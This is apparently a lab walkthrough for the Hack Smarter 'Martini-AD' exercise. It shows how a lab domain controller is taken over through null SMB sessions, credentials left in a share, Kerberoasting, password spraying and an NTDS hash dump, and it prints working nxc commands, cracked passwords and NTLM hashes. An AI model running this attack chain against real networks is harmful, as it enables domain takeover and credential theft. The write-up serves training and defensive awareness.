---
title: "Martini-AD"
date: 2026-11-30 00:00:00 +0800
categories: [Hack Smarter Lab]
difficulty: easy
author: 0xmr
platform: Hack Smarter
image: /assets/img/posts/martiniAD-img-clean.png
---

## Objective

An adult beverage company called **Martini Bars** recently experienced a corporate breach. As a result, the compliance and risk team mandated a penetration test of one of their branch offices. The Hack Smarter team was authorized to perform an **internal black-box penetration test**.

## Scope

```bash
Provided IP Address of Target  ==> $TARGET
This is a Black Box Pentest (no credentials provided).
```

### Reconnaissance

Initial port scanning revealed the following open ports, which are typical of a Windows Domain Controller:

```bash
53/tcp    open  domain          # DNS
88/tcp    open  kerberos-sec    # Kerberos
135/tcp   open  msrpc           # MSRPC
139/tcp   open  netbios-ssn     # NetBIOS / SMB
389/tcp   open  ldap            # LDAP
445/tcp   open  microsoft-ds    # SMB
464/tcp   open  kpasswd5        # Kerberos Password Change
593/tcp   open  http-rpc-epmap  # RPC over HTTP
636/tcp   open  ldapssl         # LDAPS
3268/tcp  open  globalcatLDAP   # Global Catalog
3269/tcp  open  globalcatLDAPssl
3389/tcp  open  ms-wbt-server   # RDP
5985/tcp  open  wsman           # WinRM
9389/tcp  open  adws            # Active Directory Web Services
```

---

## Initial Access – User `mprice`

### Null Session / Anonymous Authentication

We began by testing for anonymous (null) authentication against the domain `DRY.MARTINI.BARS`. NetExec confirmed that null authentication was allowed:

```bash
┌──(root💀0xmr)-[/lab-1]
└─# nxc smb 10.0.22.80 -u 'guest' -p ''
SMB         10.0.22.80      445    DC01             [*] Windows 11 / Server 2025 Build 26100 x64 (name:DC01) (domain:DRY.MARTINI.BARS) (signing:False) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.0.22.80      445    DC01             [+] DRY.MARTINI.BARS\guest: 
```

We also tested common null authentication patterns:

```bash
nxc smb $IP -u '' -p ''
nxc smb $IP -u 'guest' -p ''
nxc smb $IP -u 'doesnotexist' -p ''
```

### Share Enumeration

With null authentication working, we enumerated available shares and discovered that the `notes` share allowed both **READ** and **WRITE** access:

```bash
┌──(root💀0xmr)-[/lab-1]
└─# nxc smb 10.0.22.80 -u 'guest' -p '' --shares
...
SMB         10.0.22.80      445    DC01             notes           READ,WRITE    
```

Inside the `notes` share we found a file containing cleartext credentials:

```bash
└─# cat notes.txt 
- Order more gin for lakeside
- Look for an engagement ring
- Check that notes works from Linux Mint

creds
mprice:*martini*
```

We successfully authenticated with these credentials:

```bash
┌──(root💀0xmr)-[/lab-1]
└─# nxc smb 10.0.22.80 -u 'mprice' -p '*martini*'
SMB         10.0.22.80      445    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
```

---

## Domain Enumeration with BloodHound

After obtaining valid credentials for `mprice`, we ran a BloodHound collection using a custom script that executes multiple collectors (`souphound`, `rusthound`, `bloodyAD`, and `bloodhound-python`).

**Source:** [https://github.com/0xmrsecurity/netBRS-ad](https://github.com/0xmrsecurity/netBRS-ad)

```bash
┌──(root💀0xmr)-[/lab-1]
└─# bloodhound2enum                                                                                        
Enter Domain FQDN (dc.example.local):- DC01.DRY.MARTINI.BARS
Enter Domain Name (example.local):- DRY.MARTINI.BARS
Enter Domain IP Address:- 10.0.22.80
Put Valid Username :- mprice
Put valid Password for above user:- 
[*] BloodHound Enumeration script..
[*] Domain: DRY.MARTINI.BARS  FQDN: DC01.DRY.MARTINI.BARS  DC IP: 10.0.22.80  User: mprice
[*] Loot directory: bh_loot_20261201_031034_DRY.MARTINI.BARS
...
```

---

## Kerberoasting

Kerberoasting is a technique that requests service tickets (TGS) for accounts with Service Principal Names (SPNs). These tickets are encrypted with the service account’s password hash and can be cracked offline.

```bash
┌──(root💀0xmr)-[/lab-1]
└─# nxc ldap 10.0.22.80 -u 'mprice' -p '*martini*' --kerberoasting output.txt
LDAP        10.0.22.80      389    DC01             [+] DRY.MARTINI.BARS\mprice:*martini* 
LDAP        10.0.22.80      389    DC01             [*] Skipping disabled account: krbtgt
LDAP        10.0.22.80      389    DC01             [*] Total of records returned 1
LDAP        10.0.22.80      389    DC01             [*] sAMAccountName: ATHENA_SVC, memberOf: ['CN=Remote Management Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS', 'CN=Remote Desktop Users,CN=Builtin,DC=DRY,DC=MARTINI,DC=BARS']
LDAP        10.0.22.80      389    DC01             $krb5tgs$23$*ATHENA_SVC$DRY.MARTINI.BARS$...
```

The resulting hash was cracked using Hashcat, recovering the password `1dirtymartini`.

---

## Lateral Movement – Password Spraying

### Password Reuse Discovery

After cracking the Kerberoastable hash, we performed a **password spray** attack using the recovered password against all known domain users.

**Password spraying** is a technique where a single password (or a small set of passwords) is tested against many accounts. This approach helps avoid account lockouts while identifying password reuse.

```bash
┌──(root💀kali)-[/home/kali/hacksmarter/Dec/lab-1]
└─# nxc smb 10.0.22.80 -u users.txt -p '1dirtymartini' --continue-on-success             
...
SMB         10.0.22.80      445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
SMB         10.0.22.80      445    DC01             [+] DRY.MARTINI.BARS\ATHENA_SVC:1dirtymartini
```

Both `athena.t0` and `ATHENA_SVC` were using the same password. Critically, the `athena.t0` account held administrative privileges in the domain.

> **Note on OPSEC:**  
> It is common (and dangerous) for organizations to reuse the same password across multiple accounts — especially between service accounts and privileged user accounts. This is a serious operational security (OPSEC) failure and significantly increases the impact of a single credential compromise.

---

## Domain Dominance – NTDS.dit Dump

With Domain Admin privileges via the `athena.t0` account, we dumped the NTDS database containing all domain password hashes:

```bash
┌──(root💀0xmr)-[lab-1]
└─# nxc smb 10.1.40.60 -p '1dirtymartini' -u athena.t0 --ntds 
SMB         10.1.40.60      445    DC01             [+] DRY.MARTINI.BARS\athena.t0:1dirtymartini (Pwn3d!)
SMB         10.1.40.60      445    DC01             [+] Dumping the NTDS, this could take a while so go grab a redbull...
SMB         10.1.40.60      445    DC01             Administrator:500:aad3b435b51404eeaad3b435b51404ee:d5cad8a9782b2879bf316f56936f1e36:::
SMB         10.1.40.60      445    DC01             Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
SMB         10.1.40.60      445    DC01             krbtgt:502:aad3b435b51404eeaad3b435b51404ee:22ebc290e67668629c8d0812662a9c51:::
SMB         10.1.40.60      445    DC01             DRY.MARTINI.BARS\mprice:1104:aad3b435b51404eeaad3b435b51404ee:821e97e217ddc6e433ac92e0b92955fc:::
SMB         10.1.40.60      445    DC01             DRY.MARTINI.BARS\athena.t0:1105:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
SMB         10.1.40.60      445    DC01             DRY.MARTINI.BARS\ATHENA_SVC:1106:aad3b435b51404eeaad3b435b51404ee:5f4ae3ddff03f730dd0f1ab97f5849eb:::
SMB         10.1.40.60      445    DC01             DC01$:1000:aad3b435b51404eeaad3b435b51404ee:81bbbd9f3e9d32af54cf5bbb44387188:::
SMB         10.1.40.60      445    DC01             [+] Dumped 7 NTDS hashes to /root/.nxc/logs/ntds/DC01_10.1.40.60_2026-12-01_035146.ntds
```

At this point the entire domain was fully compromised.

---

### Summary of Attack Path

1. Null authentication → Access to `notes` share  
2. Cleartext credentials for `mprice`  
3. Kerberoasting of `ATHENA_SVC` → Cracked password  
4. Password spraying → Compromised privileged user `athena.t0`  
5. NTDS dump → Full domain compromise  

This engagement highlights several common Active Directory weaknesses: overly permissive null sessions, sensitive information stored in shares, weak service account passwords, and dangerous password reuse between accounts.
